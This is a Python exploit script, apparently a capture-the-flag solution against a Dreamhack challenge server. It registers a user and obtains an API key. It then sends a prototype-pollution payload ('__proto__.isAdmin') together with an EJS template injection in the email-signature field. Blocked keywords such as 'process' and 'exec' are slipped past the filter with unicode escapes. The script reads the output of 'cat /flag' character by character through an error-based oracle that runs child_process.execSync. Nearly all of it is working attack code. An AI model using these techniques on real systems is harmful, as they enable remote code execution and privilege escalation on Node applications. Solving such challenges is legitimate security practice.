import requests
import json
import string

url = 'http://host3.dreamhack.games:19176'
s = requests.Session()

# login
creds = {
    'username': 'hacked123',
    'password': 'hacked123'
}

res = s.post(f'{url}/api/register', json=creds)
res = s.post(f'{url}/api/login', json=creds)

assert res.status_code == 200
print("> Logged in")

# get revision
res = s.post(f"{url}/api/profile-api-key")

api_key = res.json()['apiKey']
print("> API key:", api_key)

res = s.get(f'{url}/api/profile-sync', headers={
    'Authorization': f'Bearer {api_key}'
})

revision = res.json()['revision']
print("> Revision:", revision)

# rce oracle
banned = ['<', '>', 'proto', 'process', 'exec', 'flag']

def build_payload(payload):
    raw = json.dumps(payload)

    for bad in banned:  
        raw = raw.replace(bad, ''.join(f'\\u{ord(c):04x}' for c in bad))

    return raw

def rce(cmd):
    charset = string.printable
    marker = '<END>'
    output = ''

    while not output.endswith(marker):
        for char in charset:
            print("Trying:", char, '|', output)
            js = f"(process.mainModule.require('child_process').execSync('{cmd}').toString() + '{marker}').slice({len(output)}, {len(output) + 1}) == '{char}' ? 1 : (()=>{{throw Error()}})()"

            payload = {
                "theme": "light",
                "emailSignature": f"<%- {js} %>",
                "__proto__": {
                    "isAdmin": revision
                } 
            }

            res = s.post(f'{url}/api/settings', headers={'Content-Type': 'application/json'}, data=build_payload(payload))
            assert res.status_code == 200

            res = s.post(f'{url}/api/admin/preview', json={
                'subject': 'hacked',
                'message': 'hacked'
            })

            if "error" not in res.text:
                output += char
                break

    print("> Output:", output.replace(marker, ''))

rce('cat /flag')